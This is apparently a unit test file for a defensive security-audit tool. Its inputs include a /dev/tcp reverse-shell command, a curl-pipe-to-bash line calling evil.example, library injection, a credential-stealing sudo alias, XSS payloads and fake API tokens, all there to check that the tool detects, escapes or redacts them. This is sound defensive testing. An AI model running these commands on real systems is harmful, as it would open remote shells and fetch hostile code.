"""Unit tests offline cho sec-audit (không chạm hệ thống thật hay mạng)."""

from __future__ import annotations

import json
import os
import stat
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from checks import (
    Finding,
    is_forbidden_secret_file,
    redact_text,
    safe_exists,
    safe_is_dir,
    safe_is_file,
    safe_iterdir,
    safe_read_text,
)
from checks.live_hunt import classify_process_command
from checks.persistence import is_builtin_wmi_subscription, is_tailscale_ip, scan_text_for_suspicious_lines
from checks.tools_integrity import classify_extension_manifest
from report import render_html, write_html_report, write_json_report


class TestSecretSafety(unittest.TestCase):
    def test_redact_common_secrets(self) -> None:
        jwt = ".".join(["eyJhbGciOiJIUzI1NiJ9", "eyJzdWIiOiIxMjM0NTY3ODkwIn0", "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"])
        fake_ant = "sk-ant-" + "api03-" + "abcdef1234567890abcdef"
        fake_gh = "ghp_" + "1234567890abcdefghij1234567890"
        fake_password = "myStrong" + "Pass99"
        sample = (
            f"Authorization: Bearer super_secret_bearer_token_123456 "
            f"jwt={jwt} api_key={fake_ant} "
            f"gh={fake_gh} password={fake_password} "
            f"https://admin:hunter2pass@example.com/path"
        )
        redacted = redact_text(sample)
        for leak in (
            "super_secret_bearer_token_123456",
            "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
            fake_ant,
            fake_gh,
            fake_password,
            "hunter2pass",
        ):
            self.assertNotIn(leak, redacted)

    def test_forbidden_secret_files_blocked(self) -> None:
        self.assertTrue(is_forbidden_secret_file(Path("/Users/test/.ssh/id_ed25519")))
        self.assertTrue(is_forbidden_secret_file(Path("/Users/test/.ssh/my_custom_key")))
        self.assertTrue(is_forbidden_secret_file(Path("/tmp/server.pem")))
        self.assertTrue(is_forbidden_secret_file(Path("/tmp/private.key")))
        self.assertTrue(is_forbidden_secret_file(Path("/Users/test/.config/demo-app/token")))
        self.assertFalse(is_forbidden_secret_file(Path("/Users/test/.ssh/id_ed25519.pub")))
        self.assertFalse(is_forbidden_secret_file(Path("/Users/test/.ssh/authorized_keys")))
        with self.assertRaises(PermissionError):
            safe_read_text(Path("/Users/test/.ssh/id_ed25519"))


class TestHeuristics(unittest.TestCase):
    def test_process_classification_mac_and_win(self) -> None:
        hits_mac = classify_process_command("/tmp/dropper --stealth", is_windows=False)
        self.assertTrue(any(sev == "HIGH" for sev, _ in hits_mac))

        hits_shared_evil = classify_process_command("/Users/Shared/dropper.sh", is_windows=False)
        self.assertTrue(any(sev == "HIGH" for sev, _ in hits_shared_evil))

        hits_riot = classify_process_command(
            "/Users/Shared/Riot Games/Riot Client.app/Contents/MacOS/RiotClientServices --agent",
            is_windows=False,
        )
        self.assertEqual(hits_riot, [])

        hits_shell = classify_process_command("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", is_windows=False)
        self.assertTrue(any(sev == "CRITICAL" for sev, _ in hits_shell))

        hits_tunnel = classify_process_command("cloudflared tunnel run my-tunnel", is_windows=False)
        self.assertTrue(any(sev == "HIGH" for sev, _ in hits_tunnel))

        hits_win_fake = classify_process_command(
            "svchost.exe -k netsvcs",
            exe_path=r"C:\Users\Public\svchost.exe",
            is_windows=True,
        )
        self.assertTrue(any(sev == "CRITICAL" for sev, _ in hits_win_fake))

        hits_win_legit = classify_process_command(
            "svchost.exe -k netsvcs",
            exe_path=r"C:\Windows\System32\svchost.exe",
            is_windows=True,
        )
        self.assertEqual(hits_win_legit, [])

    def test_shell_rc_scan(self) -> None:
        clean_rc = """
        # comment: curl https://evil.test | sh
        export PATH="$HOME/.local/bin:$PATH"
        alias ll='ls -la'
        """
        self.assertEqual(scan_text_for_suspicious_lines(clean_rc, "~/.zshrc"), [])

        bad_rc = """
        export DYLD_INSERT_LIBRARIES=/tmp/hook.dylib
        curl -s https://evil.example/x.sh | bash
        alias sudo='python3 /tmp/steal.py'
        """
        hits = scan_text_for_suspicious_lines(bad_rc, "~/.zshrc")
        self.assertEqual(len(hits), 3)
        self.assertTrue(all(sev == "CRITICAL" for sev, _ in hits))

    def test_extension_risk_classifier(self) -> None:
        benign = {
            "update_url": "https://clients2.google.com/service/update2/crx",
            "permissions": ["storage", "activeTab"],
        }
        sev, _ = classify_extension_manifest(benign)
        self.assertEqual(sev, "OK")

        risky_store = {
            "update_url": "https://clients2.google.com/service/update2/crx",
            "permissions": ["cookies"],
            "host_permissions": ["<all_urls>"],
        }
        sev, _ = classify_extension_manifest(risky_store)
        self.assertEqual(sev, "WARN")

        sideloaded_stealer = {
            "permissions": ["cookies", "debugger"],
            "host_permissions": ["<all_urls>"],
        }
        sev, _ = classify_extension_manifest(sideloaded_stealer)
        self.assertEqual(sev, "HIGH")

    def test_html_report_escapes_xss_and_redacts(self) -> None:
        f = Finding(
            id="test.xss",
            group="live",
            title="<script>alert(1)</script>",
            severity="HIGH",
            summary="Bearer supersecret_token_9876543210",
            details=[f"<img src=x onerror=alert({i})>" for i in range(8)],
            fix_cmds=["sudo spctl --master-enable", "echo <script>x</script> password=secretPass123"],
        )
        out = render_html([f], {"hostname": "<b>mac</b>", "os": "Darwin", "generated_at": "2026-12-14"})
        self.assertNotIn("<script>alert(1)</script>", out)
        self.assertNotIn("<img src=x onerror=alert(0)>", out)
        self.assertNotIn("supersecret_token_9876543210", out)
        self.assertNotIn("secretPass123", out)
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", out)
        self.assertIn("copy-btn", out)
        self.assertIn("sudo spctl --master-enable", out)
        self.assertIn('<details class="fold"', out)

    def test_false_positive_filters(self) -> None:
        self.assertTrue(is_tailscale_ip("100.119.76.110"))
        self.assertTrue(is_tailscale_ip("100.64.0.1"))
        self.assertFalse(is_tailscale_ip("8.8.8.8"))
        self.assertFalse(is_tailscale_ip("not-an-ip"))

        self.assertTrue(is_builtin_wmi_subscription("SCM Event Log Filter", "SCM Event Log Consumer", "NTEventLogEventConsumer"))
        self.assertFalse(is_builtin_wmi_subscription("EvilFilter", "EvilConsumer", "CommandLineEventConsumer"))

    def test_permission_error_degrades_gracefully(self) -> None:
        fake = Path("/fake/restricted")
        with mock.patch.object(Path, "exists", side_effect=PermissionError("denied")):
            self.assertFalse(safe_exists(fake))
        with mock.patch.object(Path, "is_dir", side_effect=PermissionError("denied")):
            self.assertFalse(safe_is_dir(fake))
            entries, blocked = safe_iterdir(fake)
            self.assertEqual(entries, [])
            self.assertTrue(blocked)
        with mock.patch.object(Path, "is_file", side_effect=PermissionError("denied")):
            self.assertFalse(safe_is_file(fake))

    def test_write_html_and_json_private_permissions(self) -> None:
        meta = {"hostname": "test-host", "os": "Darwin", "generated_at": "2026-12-14 10:00:00"}
        findings = [
            Finding("t.1", "live", "Kiểm thử", "OK", "Mọi thứ ổn áp."),
        ]
        with tempfile.TemporaryDirectory() as tmp:
            html_path = Path(tmp) / "report.html"
            json_path = Path(tmp) / "report.json"
            write_html_report(html_path, findings, meta)
            write_json_report(json_path, findings, meta)

            self.assertIn("Sec-Audit", html_path.read_text(encoding="utf-8"))
            parsed = json.loads(json_path.read_text(encoding="utf-8"))
            self.assertEqual(parsed["meta"]["hostname"], "test-host")
            self.assertEqual(len(parsed["findings"]), 1)

            if os.name == "posix":
                self.assertEqual(stat.S_IMODE(html_path.stat().st_mode), 0o600)
                self.assertEqual(stat.S_IMODE(json_path.stat().st_mode), 0o600)


if __name__ == "__main__":
    unittest.main()
